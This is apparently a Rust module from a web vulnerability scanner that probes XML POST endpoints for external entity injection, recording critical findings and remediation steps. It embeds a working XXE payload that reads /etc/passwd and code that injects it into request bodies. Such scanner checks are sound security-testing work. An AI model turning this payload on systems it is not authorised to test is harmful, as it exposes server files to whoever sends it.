use super::*;

/// External entity reading a file every Unix host has, whose content is a
/// string no ordinary response carries by accident.
const XXE_DOCTYPE: &str = "<!DOCTYPE creed [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]>";
const XXE_ENTITY: &str = "&xxe;";
const XXE_MARKER: &str = "root:x:0:0:";

/// XML external entity injection: the parser resolves an entity that reads a
/// local file and the contents come back in the response. The check only runs
/// on an injection point whose body is already XML — without a discovered XML
/// endpoint there is nothing to inject into, and guessing one would only
/// manufacture false positives.
pub struct XxeCheck;

#[async_trait]
impl ExposureCheck for XxeCheck {
    async fn run(
        &self,
        context: &CheckContext<'_>,
        transport: &dyn Transport,
    ) -> Vec<CheckFinding> {
        let mut findings = Vec::new();
        for point in xml_post_points(context) {
            if let Some(finding) = probe_point(context, transport, &point).await {
                findings.push(finding);
            }
        }
        findings
    }
}

fn xml_post_points(context: &CheckContext<'_>) -> Vec<crate::domain::web::checks::InjectionPoint> {
    context
        .injection_points
        .iter()
        .filter(|point| point.method == crate::domain::web::ports::HttpMethod::Post)
        .filter(|point| {
            point
                .body
                .as_deref()
                .is_some_and(|body| body.trim_start().starts_with('<'))
        })
        .take(MAX_PROBE_POINTS)
        .cloned()
        .collect()
}

async fn probe_point(
    context: &CheckContext<'_>,
    transport: &dyn Transport,
    point: &crate::domain::web::checks::InjectionPoint,
) -> Option<CheckFinding> {
    let control = Probe::from_point(point, "creed1");
    let Ok(control_response) = probe_fetch(transport, context, &control).await else {
        return None;
    };
    if String::from_utf8_lossy(&control_response.body).contains(XXE_MARKER) {
        return None;
    }

    let (url, body) = point.with_payload(XXE_ENTITY);
    let body = inject_doctype(body?);
    let probe = Probe {
        url,
        method: crate::domain::web::ports::HttpMethod::Post,
        body: Some(body.clone()),
    };
    let Ok(response) = probe_fetch(transport, context, &probe).await else {
        return None;
    };
    if !String::from_utf8_lossy(&response.body).contains(XXE_MARKER) {
        return None;
    }

    Some(
        CheckFinding {
            kind: FindingKind::Exposure,
            severity: Severity::Critical,
            confidence: Confidence::Confirmed,
            title: format!("XML external entity injection via '{}' parameter", point.param),
            url: probe.url.clone(),
            detail: serde_json::json!({
                "check": "xxe",
                "param": point.param,
                "url": probe.url,
                "method": "POST",
                "body": body,
            }),
            validation: Some(ValidationResult::confirmed(
                ValidationMethod::Structural,
                "the entity returned the contents of /etc/passwd",
            )),
        }
        .with_exploit(
            Exploit::new(
                "The XML parser resolves external entities, so an attacker can read local files, reach internal services over the network, and often cause a denial of service",
                Proof::BodyContains {
                    marker: XXE_MARKER.to_string(),
                },
            )
            .steps(&[
                "Declare an entity that reads a local file",
                "Reference it in the XML body so the parser expands it into the response",
                "Disable external entity resolution in the XML parser",
            ]),
        ),
    )
}

/// Place the DOCTYPE after an XML declaration if one is present, before the
/// root element otherwise.
fn inject_doctype(body: String) -> String {
    let declaration_end = if body.trim_start().starts_with("<?xml") {
        body.find("?>").map(|end| end + 2)
    } else {
        None
    };
    match declaration_end {
        Some(end) => {
            let (declaration, remainder) = body.split_at(end);
            format!(
                "{}\n{}\n{}",
                declaration.trim_end(),
                XXE_DOCTYPE,
                remainder.trim_start()
            )
        }
        None => format!("{}\n{}", XXE_DOCTYPE, body),
    }
}
